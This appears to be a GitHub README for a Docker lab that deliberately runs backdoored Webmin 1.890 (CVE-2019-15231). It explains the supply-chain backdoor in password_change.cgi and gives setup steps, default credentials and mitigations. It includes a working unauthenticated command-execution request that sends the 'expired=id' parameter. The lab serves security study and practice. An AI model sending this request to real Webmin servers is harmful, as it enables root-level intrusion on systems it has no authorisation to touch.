# Webmin 1.890 — Remote Code Execution Lab



\<p align="center">   \<strong>Intentionally Vulnerable Webmin Environment\</strong> \</p>

\<p align="center">   ![Webmin]\([https://img.shields.io/badge/Webmin-1.890-red?style=for-the-badge](https://img.shields.io/badge/Webmin-1.890-red?style=for-the-badge))   ![CVE]\([https://img.shields.io/badge/CVE-2019--15231-critical?style=for-the-badge](https://img.shields.io/badge/CVE-2019--15231-critical?style=for-the-badge))   ![RCE]\([https://img.shields.io/badge/Vulnerability-RCE-darkred?style=for-the-badge](https://img.shields.io/badge/Vulnerability-RCE-darkred?style=for-the-badge))   ![Docker]\([https://img.shields.io/badge/Docker-Lab-blue?style=for-the-badge&logo=docker](https://img.shields.io/badge/Docker-Lab-blue?style=for-the-badge\&logo=docker)) \</p>

\<p align="center">   Cybersecurity Research | Linux | Docker | Web Exploitation \</p>

---

## Overview

A Docker-based vulnerable environment running **Webmin 1.890**, created for cybersecurity research, penetration testing practice, and vulnerability analysis.

This version contains a historical backdoor in its password-changing functionality that allows unauthenticated remote command execution.

The lab provides an isolated environment for studying the vulnerability without installing the vulnerable software directly on your host machine.

> [!WARNING]
> This environment is intentionally vulnerable. It uses default credentials and can allow root-level command execution. Run it locally or in an isolated lab only. Never expose it to the public Internet.

## Vulnerability Information

| Property          | Value                                |
| :---------------- | :----------------------------------- |
| Software          | Webmin                               |
| Version           | 1.890                                |
| CVE               | CVE-2019-15231                       |
| Vulnerability     | Backdoor / Remote Code Execution     |
| Authentication    | Not required for the vulnerable path |
| Impact            | Arbitrary OS command execution       |
| Execution Context | Root                                 |
| Endpoint          | `/password_change.cgi`               |
| Default Port      | `10000`                              |

## Technical Details

### Root Cause

The vulnerability originated from a malicious modification to the Webmin source code distributed in the 1.890 release.

According to Webmin's security advisory, its development build server was compromised, resulting in a modified `password_change.cgi` script being included in the distributed package.

### Vulnerable Parameter

The affected endpoint is:

```text
/password_change.cgi
```

The backdoor processes the `expired` parameter and passes its value to a shell command through Perl's command-execution mechanism.

The vulnerable behavior can be represented as:

```perl
qx/$in{'expired'}/
```

This causes the supplied parameter value to be interpreted as a shell command.

For example:

```text
expired=id
```

The `id` command is executed by the Webmin process.

Because Webmin normally runs with root privileges, successful exploitation can result in root-level command execution.

### Affected Versions

- **Webmin 1.890:** Vulnerable by default.
- **Webmin 1.900–1.920:** Related backdoor, with exploitation dependent on the expired-password functionality being enabled.
- **Webmin 1.930:** The backdoor was removed.

This incident is an example of a software supply-chain compromise.

## Proof of Concept

A minimal HTTP request demonstrating the vulnerable parameter:

```http
POST /password_change.cgi HTTP/1.1
Host: 127.0.0.1:10000
User-Agent: Mozilla/5.0
Accept: */*
Content-Type: application/x-www-form-urlencoded
Connection: close

expired=id
```

### Expected Result

On the vulnerable installation, the backdoor processes the `expired` parameter as a shell command.

The following command can be used as a basic execution test:

```bash
id
```

It identifies the account under which the command executes.

> **Note:** This is a simplified request for illustrating the vulnerable parameter. Captured browser requests may include additional headers or cookies. Never publish real session identifiers or authentication tokens.

## Installation & Setup

### Requirements

- Docker Engine
- Docker CLI
- Git

### 1. Clone the Repository

```bash
git clone https://github.com/the0x-pwn/webmin-v1.890.git
```

```bash
cd webmin-v1.890
```

### Project Structure

```text
webmin-v1.890/
├── Dockerfile
└── README.md
```

### 2. Build the Image

```bash
docker build -t webmin-1.890 -f Dockerfile .
```

The Dockerfile performs the following tasks:

- Uses Ubuntu 20.04 as the base image.
- Installs the required dependencies.
- Downloads `webmin_1.890_all.deb`.
- Installs Webmin 1.890.
- Configures the lab root password.
- Defines the Webmin startup command.

The downloaded package is temporarily stored at:

```text
/tmp/webmin.deb
```

### 3. Start the Container

The following command binds Webmin to localhost only:

```bash
docker run -d \
  --name webmin \
  -p 127.0.0.1:10000:10000 \
  webmin-1.890
```

### 4. Verify the Container

Check the running container:

```bash
docker ps
```

View container logs:

```bash
docker logs webmin
```

### 5. Access Webmin

Open the following address:

```text
https://127.0.0.1:10000
```

**Default Credentials**

| Username | Password  |
| :------- | :-------- |
| `root`   | `labpass` |

Your browser may display a certificate warning because the lab uses a local HTTPS service.

## Managing Credentials

### Change the Root Password

```bash
docker exec -it webmin \
  /usr/share/webmin/changepass.pl \
  /etc/webmin root NEW_PASSWORD
```

Replace `NEW_PASSWORD` with your preferred password.

Example:

```bash
docker exec -it webmin \
  /usr/share/webmin/changepass.pl \
  /etc/webmin root StrongPassword123
```

This changes the Webmin password for the `root` account.

**Username:** The `changepass.pl` utility changes passwords, not usernames. Additional Webmin users can be configured through Webmin's user and access-control settings.

## Docker Management

| Action           | Command                   |
| :--------------- | :------------------------ |
| Stop             | `docker stop webmin`      |
| Start            | `docker start webmin`     |
| Restart          | `docker restart webmin`   |
| View logs        | `docker logs -f webmin`   |
| Remove container | `docker rm -f webmin`     |
| Remove image     | `docker rmi webmin-1.890` |

## Learning Objectives

This lab helps develop practical knowledge of:

- HTTP request analysis.
- Parameter manipulation.
- CGI application security.
- OS command execution.
- Unauthenticated Remote Code Execution.
- Linux root privileges.
- Software supply-chain attacks.
- Docker-based vulnerability reproduction.
- Web security testing with Burp Suite and Caido.

## Mitigation

For real Webmin installations:

1. Upgrade vulnerable installations to a fixed version.
2. Obtain software from trusted sources.
3. Restrict access to the Webmin management interface.
4. Avoid exposing port `10000` directly to the Internet.
5. Monitor suspicious requests to `password_change.cgi`.
6. Investigate unexpected commands executed by Webmin processes.

## References

- [Official Webmin Security Advisory](https://webmin.com/security/)
- [Webmin Source Code](https://github.com/webmin/webmin)
- [Rapid7 — Webmin Backdoor Exploit](https://github.com/rapid7/metasploit-framework/blob/master/documentation/modules/exploit/linux/http/webmin_backdoor.md)
- [CVE-2019-15231 — NVD](https://nvd.nist.gov/vuln/detail/CVE-2019-15231)

---

\<p align="center">
&#x20; \<strong>Built for Learning. Designed for Research.\</strong>
\</p>

\<p align="center">
&#x20; \<sub>Use responsibly. Only test systems you own or have explicit authorization to assess.\</sub>
\</p>
